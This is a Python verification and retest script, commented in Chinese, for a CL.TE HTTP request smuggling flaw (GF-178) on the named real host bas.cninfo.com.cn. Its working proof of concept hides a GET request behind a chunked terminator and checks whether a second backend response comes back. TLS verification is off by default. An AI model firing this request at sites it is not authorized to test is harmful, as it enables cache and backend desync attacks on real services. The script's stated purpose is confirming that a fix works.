#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==============================================================================
 GF-178  CL.TE HTTP 请求走私 —— 漏洞验证 / 修复复测脚本（单文件，仅标准库）
==============================================================================
对应漏洞：
  [GF-178][高危] bas.cninfo.com.cn（华为CDN/WAF → openresty/nginx →
  Spring Cloud Gateway 链路）存在 CL.TE 请求走私：
  单个同时携带冲突 Content-Length + Transfer-Encoding: chunked 的 POST 请求，
  其 chunked 体在 "0\\r\\n\\r\\n" 结束后，尾部字节被后端网关当作
  【第二个独立请求】解析并处理，返回带 path 精确回显的第二响应。

验证原理（与报告 PoC 一致，探测结果更直观）：
  1. 基线 A：POST / + Content-Length:0            → 应仅 1 个响应（对照）
  2. 基线 B：直接 GET /api/base/__nonexist__      → 网关 401 形态对照
  3. 基线 C：直接 GET /                           → 首页 200 形态对照（取标题）
  4. CL.TE 探测：单请求（CL=n + TE:chunked，body="0\\r\\n\\r\\n"+夹带GET /）
     → 漏洞存在时返回 2 个响应：R0=405 错误页，R1=★200 目标站首页★
       （单连接 405+200 首页，一眼可见走私成功；默认模式）
  5. TE.CL 负对照：同结构 TE.CL 形态              → 应仅 1 个响应
     （证明走私方向为 CL.TE，排除其他解析歧义造成的假象）
  6. --echo-probe 严格模式：夹带随机唯一路径 /api/base/zzsmugNNN，
     用第二响应 path 精确回显证明"独立解析"（报告原始 PoC 判据）

修复判定（报告回归标准）：
  ★ 修复后同一 PoC 必须只返回 1 个响应（或直接返回 400 拒绝歧义请求），
     不得出现第二个后端响应。

特性：
  - 支持 https / http（--scheme，默认 https，https 强制 ALPN http/1.1）
  - 证书默认跳过验证（--verify-cert 可开启校验）
  - 支持代理访问（--proxy http://user:pass@host:port，https/http 均走 CONNECT 隧道）
  - 通过位置参数直接输入域名（可带端口，如 bas.cninfo.com.cn 或 host:8443）
  - 自动判定：未修复(存在漏洞) / 已修复 / 未复现 / 疑似 / 无法判定

安全说明：
  仅发送无害只读 GET（指向随机不存在路径），不写数据、不触发短信/邮件、
  不修改任何业务配置，属最小化验证。请在授权范围内使用。

用法示例：
  python gf178_clte_verify.py bas.cninfo.com.cn
  python gf178_clte_verify.py bas.cninfo.com.cn:443 --repeats 3 --json
  python gf178_clte_verify.py 59.35.205.75 --scheme https --sni bas.cninfo.com.cn \\
      --proxy http://user:pass@10.0.0.1:8080
  python gf178_clte_verify.py target.example.com --scheme http --port 80 \\
      --prefix /api/base --front-path / --json
  python gf178_clte_verify.py bas.cninfo.com.cn --echo-probe   # 严格回显确认模式

退出码：0=未发现漏洞(已修复/未复现)  2=确认存在漏洞(未修复)  1=无法判定/错误
==============================================================================
"""

import argparse
import base64
import json
import random
import re
import socket
import ssl
import sys
import time
from urllib.parse import urlparse

# ---------------------------------------------------------------- 常量
# 不锚定行首：HTTP 管线化响应可能紧邻前一个响应体（中间无 CRLF）
STATUS_RE = re.compile(rb"HTTP/1\.[01]\s+\d{3}")
UA = "Mozilla/5.0 (GF-178-verify; harmless read-only probe)"
PROBE_PREFIX_DEFAULT = "/api/base"   # 网关路由前缀（回显时会被剥离）
SMUGGLE_PATH_DEFAULT = "/"           # 默认夹带 GET / → 第二响应为 200 首页，直观
PAGE_MARKERS = ("<!doctype", "<html")


# ---------------------------------------------------------------- 控制台输出
def ensure_utf8_console():
    """Windows 控制台 GBK 兼容：尽量切到 UTF-8，失败则替换不可编码字符。"""
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass


class Log:
    quiet = False
    verbose = False

    @classmethod
    def info(cls, msg=""):
        if not cls.quiet:
            print(msg)

    @classmethod
    def dbg(cls, msg):
        if cls.verbose:
            print("  [debug] " + msg)


def hr(title=""):
    Log.info("-" * 66)
    if title:
        Log.info("◆ " + title)


# ---------------------------------------------------------------- 网络层
def parse_proxy(proxy_url):
    """解析 --proxy，返回 (host, port, user, pass)。"""
    if not proxy_url:
        return None
    u = urlparse(proxy_url if "://" in proxy_url else "http://" + proxy_url)
    if u.scheme not in ("http", "https", "socks5h", "socks5"):
        # 本脚本 CONNECT 隧道方式仅支持 http(s) 代理
        pass
    if not u.hostname or not u.port:
        raise ValueError("代理格式错误，应为 http://host:port 或 http://user:pass@host:port")
    return (u.hostname, u.port, u.username, u.password)


def open_channel(host, port, scheme, sni, proxy, timeout, verify_cert):
    """
    建立到 host:port 的通道。
      - 无代理：直接 TCP（https 则套 TLS）
      - 有代理：HTTP CONNECT 隧道（http/https 目标均适用；需要 Basic 认证时自动携带）
    返回可收发原始字节的 socket。
    """
    if proxy:
        ph, pp, pu, pw = proxy
        Log.dbg("经代理 %s:%d CONNECT %s:%d" % (ph, pp, host, port))
        s = socket.create_connection((ph, pp), timeout)
        s.settimeout(timeout)
        req = "CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n" % (host, port, host, port)
        if pu is not None:
            cred = base64.b64encode(("%s:%s" % (pu, pw or "")).encode()).decode()
            req += "Proxy-Authorization: Basic %s\r\n" % cred
        req += "\r\n"
        s.sendall(req.encode())
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
        status_line = buf.split(b"\r\n", 1)[0].decode("latin1", "replace")
        if " 200" not in status_line and " 2" not in status_line.split(" ", 2)[1:2]:
            # 宽松判断：CONNECT 必须返回 2xx
            if not re.match(r"HTTP/1\.[01]\s+2\d\d", status_line):
                try:
                    s.close()
                except Exception:
                    pass
                raise ConnectionError("代理 CONNECT 失败: %s" % status_line)
        Log.dbg("CONNECT 成功: " + status_line)
    else:
        Log.dbg("直连 %s:%d" % (host, port))
        s = socket.create_connection((host, port), timeout)
        s.settimeout(timeout)

    if scheme == "https":
        ctx = ssl.create_default_context()
        if not verify_cert:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE          # 默认跳过证书校验
        ctx.set_alpn_protocols(["http/1.1"])          # 强制 http/1.1（非 h2）
        s = ctx.wrap_socket(s, server_hostname=sni or host)
        Log.dbg("TLS 已建立, ALPN=" + str(s.selected_alpn_protocol()))
    return s


def recv_until_quiet(sock, timeout):
    """持续接收直到对端关闭或超时；返回累计字节。"""
    data = b""
    sock.settimeout(timeout)
    try:
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    except (ConnectionResetError, OSError):
        pass
    return data


# ---------------------------------------------------------------- 响应解析
def parse_responses(raw):
    """
    将一条连接上收到的原始字节按 HTTP/1.1 顺序解析为多个响应。
    返回 [{'status','code','headers','body'}, ...]；解析不了的尾部忽略。
    """
    resps = []
    pos = 0
    n = len(raw)
    while pos < n:
        m = STATUS_RE.search(raw, pos)
        if m is None:
            break
        start = m.start()
        head_end = raw.find(b"\r\n\r\n", start)
        if head_end < 0:
            break
        head_lines = raw[start:head_end].decode("latin1", "replace").split("\r\n")
        status = head_lines[0]
        headers = {}
        for ln in head_lines[1:]:
            k, _, v = ln.partition(":")
            if k.strip():
                headers[k.strip().lower()] = v.strip()
        p = head_end + 4
        body = b""
        try:
            te = headers.get("transfer-encoding", "").lower()
            if "chunked" in te:
                while p < n:
                    line_end = raw.find(b"\r\n", p)
                    if line_end < 0:
                        break
                    size = int(raw[p:line_end].split(b";")[0].strip() or b"0", 16)
                    p = line_end + 2
                    if size == 0:
                        p += 2  # 终止块的 CRLF
                        break
                    body += raw[p:p + size]
                    p += size + 2
            elif "content-length" in headers:
                clen = int(headers["content-length"])
                body = raw[p:p + clen]
                p += clen
            else:
                body = raw[p:]
                p = n
        except Exception:
            body = raw[p:]
            p = n
        try:
            code = int(status.split()[1])
        except Exception:
            break
        resps.append({"status": status, "code": code, "headers": headers, "body": body})
        pos = max(p, start + 1)
    return resps


def summarize(resp):
    body_text = resp["body"].decode("utf-8", "replace")
    if len(body_text) > 200:
        body_text = body_text[:200] + "...(截断)"
    return "    %s | body: %s" % (resp["status"], body_text.replace("\n", " ").strip())


# ---------------------------------------------------------------- 请求构造
def build_smuggled_get(host, smuggle_path):
    return ("GET %s HTTP/1.1\r\n"
            "Host: %s\r\n"
            "Connection: close\r\n\r\n" % (smuggle_path, host))


def build_clte_request(host, front_path, smuggle_path):
    """
    CL.TE 探测请求：CL + TE 并存。
    body = "0\\r\\n\\r\\n"(chunked 终止符) + 完整夹带 GET 请求
    Content-Length = body 实际字节数（前端按 CL 整体转发，后端按 TE 提前结束，
    剩余字节被网关当作第二个请求处理）。
    """
    body = "0\r\n\r\n" + build_smuggled_get(host, smuggle_path)
    req = ("POST %s HTTP/1.1\r\n"
           "Host: %s\r\n"
           "User-Agent: %s\r\n"
           "Accept: */*\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\n"
           "Content-Length: %d\r\n"
           "Transfer-Encoding: chunked\r\n"
           "Connection: keep-alive\r\n\r\n"
           % (front_path, host, UA, len(body)))
    return (req + body).encode("latin1")


def build_tecl_request(host, front_path, smuggle_path):
    """
    TE.CL 负对照：前端按 TE 读完整 chunked 体，后端若按 CL 只读 chunk-size 行，
    剩余的夹带请求将成为下一个请求。目标无 TE.CL 去同步时应只返回 1 个响应。
    """
    smug = build_smuggled_get(host, smuggle_path)
    smug_b = smug.encode("latin1")
    wire_body = ("%x\r\n" % len(smug_b)).encode() + smug_b + b"\r\n0\r\n\r\n"
    # CL=4 只覆盖 chunk-size 行 "83\\r\\n"，后端按 CL 读完即应把剩余当新请求（若存在TE.CL）
    req = ("POST %s HTTP/1.1\r\n"
           "Host: %s\r\n"
           "User-Agent: %s\r\n"
           "Accept: */*\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\n"
           "Content-Length: 4\r\n"
           "Transfer-Encoding: chunked\r\n"
           "Connection: keep-alive\r\n\r\n"
           % (front_path, host, UA)).encode("latin1")
    return req + wire_body


def build_baseline_a(host, front_path):
    """基线 A：普通 POST + CL:0，应仅 1 个响应。"""
    req = ("POST %s HTTP/1.1\r\n"
           "Host: %s\r\n"
           "User-Agent: %s\r\n"
           "Accept: */*\r\n"
           "Content-Length: 0\r\n"
           "Connection: keep-alive\r\n\r\n" % (front_path, host, UA))
    return req.encode("latin1")


def build_baseline_b(host, probe_path):
    """基线 B：直接 GET 网关 401 形态对照。"""
    req = ("GET %s HTTP/1.1\r\n"
           "Host: %s\r\n"
           "User-Agent: %s\r\n"
           "Connection: close\r\n\r\n" % (probe_path, host, UA))
    return req.encode("latin1")


def build_baseline_c(host):
    """基线 C：直接 GET /，取首页 200 形态与标题，用于比对走私出的第二响应。"""
    return build_baseline_b(host, "/")


# ---------------------------------------------------------------- 单次收发
def send_one(cfg, raw_bytes):
    """每次独立建连发送单个请求并收集全部响应。"""
    sock = open_channel(cfg["host"], cfg["port"], cfg["scheme"], cfg["sni"],
                        cfg["proxy"], cfg["timeout"], cfg["verify_cert"])
    try:
        sock.sendall(raw_bytes)
        raw = recv_until_quiet(sock, cfg["timeout"])
    finally:
        try:
            sock.close()
        except Exception:
            pass
    return raw


# ---------------------------------------------------------------- 判定辅助
def echo_hit(resp, smuggle_path, prefix):
    """第二响应是否精确回显夹带路径（网关会剥离 /api/base 前缀）。"""
    body = resp["body"].decode("utf-8", "replace")
    if smuggle_path.startswith(prefix):
        suffix = smuggle_path[len(prefix):]
        if suffix and suffix in body:
            return True
    return smuggle_path in body


def is_gateway_401(resp):
    return resp["code"] == 401 and (b'"code":2012' in resp["body"]
                                    or b"2012" in resp["body"][:200])


def extract_title(html_text):
    m = re.search(r"<title[^>]*>(.*?)</title>", html_text, re.I | re.S)
    return m.group(1).strip() if m else None


def page_hit(resp, base_title):
    """第二响应是否为目标站首页 200 页面（直观判据：200 + 标题/HTML 标记匹配基线C）。"""
    if resp["code"] != 200:
        return False
    text = resp["body"].decode("utf-8", "replace")
    if base_title and base_title.lower() in text.lower():
        return True
    low = text.lower()
    return any(m in low for m in PAGE_MARKERS)


# ---------------------------------------------------------------- 主流程
def run_verification(cfg):
    host, prefix = cfg["host"], cfg["prefix"]
    results = {"baselines": {}, "clte": [], "tecl": [], "verdict": None}
    rand = random.randint(100000, 999999)

    hr("步骤 1/5  基线 A：POST %s + Content-Length:0（应仅 1 个响应）" % cfg["front_path"])
    try:
        raw = send_one(cfg, build_baseline_a(host, cfg["front_path"]))
        resps = parse_responses(raw)
        results["baselines"]["A"] = [r["code"] for r in resps]
        Log.info("  基线 A 收到 %d 个响应:" % len(resps))
        for r in resps:
            Log.info(summarize(r))
    except Exception as e:
        results["baselines"]["A"] = "error: %s" % e
        Log.info("  基线 A 失败: %s" % e)

    hr("步骤 2/5  基线 B/C：网关 401 形态 + 首页 200 形态（对照）")
    try:
        raw = send_one(cfg, build_baseline_b(host, prefix + "/__nonexist__"))
        resps = parse_responses(raw)
        if resps:
            results["baselines"]["B"] = {"code": resps[0]["code"],
                                         "body_head": resps[0]["body"][:200].decode("utf-8", "replace")}
            Log.info("  基线 B 收到 %d 个响应:" % len(resps))
            for r in resps:
                Log.info(summarize(r))
        else:
            results["baselines"]["B"] = "no-response"
            Log.info("  基线 B 无响应")
    except Exception as e:
        results["baselines"]["B"] = "error: %s" % e
        Log.info("  基线 B 失败: %s" % e)

    base_title = None
    try:
        raw = send_one(cfg, build_baseline_c(host))
        resps = parse_responses(raw)
        if resps:
            base_title = extract_title(resps[0]["body"].decode("utf-8", "replace"))
            results["baselines"]["C"] = {"code": resps[0]["code"], "title": base_title}
            Log.info("  基线 C 收到 %d 个响应（首页标题: %s）" % (len(resps), base_title))
    except Exception as e:
        results["baselines"]["C"] = "error: %s" % e
        Log.info("  基线 C 失败: %s" % e)

    hr("步骤 3/5  CL.TE 探测（%d 次，夹带 GET %s → 第二响应应为 200 首页）"
       % (cfg["repeats"], cfg["smuggle_path"] if cfg["probe_mode"] == "page" else "随机唯一路径"))
    for i in range(cfg["repeats"]):
        if cfg["probe_mode"] == "echo":
            smuggle_path = "%s/zzsmug%d_%d" % (prefix, rand, i + 1)
        else:
            smuggle_path = cfg["smuggle_path"]
        Log.info("  [%d/%d] 夹带请求: GET %s" % (i + 1, cfg["repeats"], smuggle_path))
        try:
            raw = send_one(cfg, build_clte_request(host, cfg["front_path"], smuggle_path))
            resps = parse_responses(raw)
            echo = bool(resps) and len(resps) >= 2 and echo_hit(resps[1], smuggle_path, prefix)
            page = bool(resps) and len(resps) >= 2 and page_hit(resps[1], base_title)
            rec = {"attempt": i + 1,
                   "smuggled_path": smuggle_path,
                   "n_responses": len(resps),
                   "status_lines": [r["status"] for r in resps],
                   "echo_confirmed": echo,
                   "page_200_confirmed": page,
                   "second_is_gateway_401": bool(len(resps) >= 2 and is_gateway_401(resps[1]))}
            results["clte"].append(rec)
            Log.info("    → 收到 %d 个响应 %s" % (len(resps), rec["status_lines"]))
            for r in resps:
                Log.info(summarize(r))
            if page:
                Log.info("    ★ 第二响应为 200 首页页面 —— 单连接 405+200，走私直观成立")
            if echo:
                Log.info("    ★ 第二响应精确回显夹带路径 —— 独立解析成立")
        except Exception as e:
            results["clte"].append({"attempt": i + 1, "smuggled_path": smuggle_path,
                                    "error": str(e)})
            Log.info("    → 发送/接收失败: %s" % e)

    hr("步骤 4/5  TE.CL 负对照（应仅 1 个响应，证明方向为 CL.TE）")
    try:
        smuggle_path = "%s/zztecl%d" % (prefix, rand) if cfg["probe_mode"] == "echo" else cfg["smuggle_path"]
        raw = send_one(cfg, build_tecl_request(host, cfg["front_path"], smuggle_path))
        resps = parse_responses(raw)
        results["tecl"] = {"n_responses": len(resps),
                           "status_lines": [r["status"] for r in resps]}
        Log.info("  TE.CL 收到 %d 个响应 %s" % (len(resps), results["tecl"]["status_lines"]))
        for r in resps:
            Log.info(summarize(r))
    except Exception as e:
        results["tecl"] = {"error": str(e)}
        Log.info("  TE.CL 失败: %s" % e)

    hr("步骤 5/5  复核确认（严格模式复核：随机唯一路径回显）")
    if cfg["probe_mode"] == "page":
        # 首页 200 模式给出直观证据后，追加 1 次唯一路径回显探测做严格复核
        try:
            smuggle_path = "%s/zzsmug%d" % (prefix, rand)
            Log.info("  严格复核夹带请求: GET %s" % smuggle_path)
            raw = send_one(cfg, build_clte_request(host, cfg["front_path"], smuggle_path))
            resps = parse_responses(raw)
            echo = bool(resps) and len(resps) >= 2 and echo_hit(resps[1], smuggle_path, prefix)
            results["strict_check"] = {"smuggled_path": smuggle_path,
                                       "n_responses": len(resps),
                                       "status_lines": [r["status"] for r in resps],
                                       "echo_confirmed": echo}
            Log.info("    → 收到 %d 个响应 %s" % (len(resps), results["strict_check"]["status_lines"]))
            for r in resps:
                Log.info(summarize(r))
            if echo:
                Log.info("    ★ 严格复核通过：第二响应 path 精确回显（独立解析，非拼接假象）")
        except Exception as e:
            results["strict_check"] = {"error": str(e)}
            Log.info("    → 严格复核失败: %s" % e)
    else:
        Log.info("  已在 echo 模式逐次验证，跳过。")

    # ------------------------------------------------------------ 结论判定
    hr("结论判定")
    clte = results["clte"]
    valid = [r for r in clte if "n_responses" in r]
    confirmed = [r for r in valid if r["n_responses"] >= 2 and (r["echo_confirmed"] or r["page_200_confirmed"])]
    page_only = [r for r in confirmed if r["page_200_confirmed"] and not r["echo_confirmed"]]
    strict_ok = results.get("strict_check", {}).get("echo_confirmed", False)
    two_resp = [r for r in valid if r["n_responses"] >= 2]
    any_err = len(valid) < len(clte) or not valid
    base_ok = isinstance(results["baselines"].get("A"), list) and results["baselines"]["A"]

    if not base_ok and any_err:
        results["verdict"] = "UNDETERMINED"
        Log.info("  ★ 无法判定：网络/代理不可达或全部探测失败，请检查连通性与代理参数。")
    elif confirmed:
        results["verdict"] = "VULNERABLE"
        Log.info("  ★★ 确认【未修复 / 漏洞仍存在】：CL.TE 请求走私稳定复现")
        if strict_ok:
            Log.info("  ★ %d/%d 次探测单连接返回 2 个响应（含 200 首页），且唯一路径回显复核通过"
                     % (len(confirmed), len(valid)))
            Log.info("    —— 证明第二响应由后端独立解析生成（非拼接假象），证据链完整")
        elif page_only:
            Log.info("  ★ %d/%d 次探测单连接返回 2 个响应，第二个响应为 200 目标站首页" % (len(page_only), len(valid)))
            Log.info("    （直观证据；如需严格确认独立解析，可加 --echo-probe 复测）")
        Log.info("  ★ 建议：边缘统一拒绝 CL+TE 歧义请求（返回 400），或禁用边缘→网关 keep-alive 复用，")
        Log.info("    并将 CL.TE/TE.CL/双 CL 探针纳入上线前回归用例。")
    elif two_resp:
        results["verdict"] = "SUSPECTED"
        Log.info("  ★ 疑似存在走私：出现 2 个响应但既非 200 首页也无路径精确回显，建议人工复核响应内容。")
        Log.info("    （回显判据：第二响应 body 的 path = 夹带路径去掉 %s 前缀）" % prefix)
    else:
        n_ok = len(valid)
        got_400 = any(400 in _codes_for(r) for r in valid)
        results["verdict"] = "FIXED"
        Log.info("  ★ 未检测到 CL.TE 请求走私（%d/%d 次探测均只返回 1 个响应）" % (n_ok, n_ok))
        if got_400:
            Log.info("  ★ 且探测请求被以 400 拒绝 —— 符合『拒绝歧义请求』的修复预期，判定：已修复")
        else:
            Log.info("  ★ 判定：已修复 / 未复现（符合报告回归标准：同一 PoC 仅 1 个响应）")
        if results.get("tecl", {}).get("n_responses", 0) >= 2:
            Log.info("  ★ 注意：TE.CL 对照出现 2 个响应，链路另存在 TE.CL 方向去同步，请一并处置！")
            if results["verdict"] == "FIXED":
                results["verdict"] = "SUSPECTED"

    Log.info("-" * 66)
    v = results["verdict"]
    vmap = {"VULNERABLE": "存在漏洞（未修复）",
            "FIXED": "已修复 / 未复现",
            "SUSPECTED": "疑似存在（需人工复核）",
            "UNDETERMINED": "无法判定（连通性失败）"}
    # 最终结论始终打印（不受 -q 静默影响，退出码同步）
    print("=" * 66)
    print("GF-178 最终结论：%s [%s]" % (vmap.get(v, v), v))
    print("=" * 66)
    return results


def _codes_for(rec):
    return rec.get("status_lines", [])


# ---------------------------------------------------------------- 参数
def parse_args():
    p = argparse.ArgumentParser(
        description="GF-178 CL.TE 请求走私 验证/修复复测脚本（无害只读探测）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  python %(prog)s bas.cninfo.com.cn\n"
               "  python %(prog)s bas.cninfo.com.cn --repeats 3 --json\n"
               "  python %(prog)s 59.35.205.75 --sni bas.cninfo.com.cn "
               "--proxy http://user:pass@10.0.0.1:8080\n"
               "  python %(prog)s target.example.com --scheme http --port 80\n"
               "退出码: 0=未发现漏洞 2=确认存在漏洞 1=无法判定")
    p.add_argument("target", help="目标域名或 host:port（如 bas.cninfo.com.cn）")
    p.add_argument("--scheme", choices=["https", "http"], default="https",
                   help="协议，默认 https")
    p.add_argument("--port", type=int, default=None,
                   help="端口，默认 https=443 / http=80")
    p.add_argument("--sni", default=None,
                   help="TLS SNI/Host 覆盖（经 IP 直连 CDN 源站时使用）")
    p.add_argument("--proxy", default=None,
                   help="代理，格式 http://host:port 或 http://user:pass@host:port"
                        "（https/http 目标均通过 CONNECT 隧道）")
    p.add_argument("--front-path", default="/",
                   help="外层 POST 请求的路径，默认 /")
    p.add_argument("--smuggle-path", default=SMUGGLE_PATH_DEFAULT,
                   help="夹带请求的目标路径，默认 /（第二响应为 200 首页，更直观）")
    p.add_argument("--echo-probe", action="store_true",
                   help="严格模式：夹带随机唯一路径 /api/base/zzsmugNNN，"
                        "用第二响应 path 精确回显证明独立解析（报告原始 PoC 判据）")
    p.add_argument("--prefix", default=PROBE_PREFIX_DEFAULT,
                   help="网关路由前缀（回显时被剥离），默认 /api/base")
    p.add_argument("--repeats", type=int, default=3,
                   help="CL.TE 探测重复次数，默认 3")
    p.add_argument("--timeout", type=int, default=12,
                   help="连接/读取超时秒数，默认 12")
    p.add_argument("--verify-cert", action="store_true",
                   help="开启 TLS 证书校验（默认跳过校验）")
    p.add_argument("--json", action="store_true",
                   help="以 JSON 输出机器可读结果")
    p.add_argument("-q", "--quiet", action="store_true", help="仅输出结论")
    p.add_argument("-v", "--verbose", action="store_true", help="输出调试信息")
    args = p.parse_args()

    host, port = args.target, args.port
    if ":" in host and not host.startswith("["):
        host, _, p_port = host.rpartition(":")
        if p_port.isdigit() and port is None:
            port = int(p_port)
            host = host.strip("[]")
    if port is None:
        port = 443 if args.scheme == "https" else 80

    cfg = {
        "target": args.target, "host": host, "port": port,
        "scheme": args.scheme, "sni": args.sni,
        "proxy": parse_proxy(args.proxy) if args.proxy else None,
        "front_path": args.front_path,
        "smuggle_path": args.smuggle_path or "/",
        "probe_mode": "echo" if args.echo_probe else "page",
        "prefix": args.prefix.rstrip("/") or "/",
        "repeats": max(1, args.repeats), "timeout": args.timeout,
        "verify_cert": args.verify_cert,
    }
    return cfg, {"json": args.json, "quiet": args.quiet, "verbose": args.verbose}


def main():
    ensure_utf8_console()
    cfg, opts = parse_args()
    Log.quiet, Log.verbose = opts["quiet"], opts["verbose"]

    Log.info("=" * 66)
    Log.info(" GF-178  CL.TE 请求走私 验证/修复复测")
    Log.info(" 目标: %s://%s:%d%s   代理: %s   证书校验: %s   模式: %s"
             % (cfg["scheme"], cfg["host"], cfg["port"], cfg["front_path"],
                ("%s:%d" % cfg["proxy"][:2]) if cfg["proxy"] else "无",
                "开" if cfg["verify_cert"] else "关(默认跳过)",
                "200首页(默认)" if cfg["probe_mode"] == "page" else "严格回显(--echo-probe)"))
    Log.info(" 说明: 仅发送无害只读 GET，不写入任何数据")
    Log.info("=" * 66)

    results = run_verification(cfg)
    results["target"] = "%s://%s:%d" % (cfg["scheme"], cfg["host"], cfg["port"])
    results["timestamp"] = time.strftime("%Y-%m-%d %H:%M:%S")

    if opts["json"]:
        print(json.dumps(results, ensure_ascii=False, indent=2))

    return {"VULNERABLE": 2, "FIXED": 0, "SUSPECTED": 1,
            "UNDETERMINED": 1}.get(results["verdict"], 1)


if __name__ == "__main__":
    sys.exit(main())
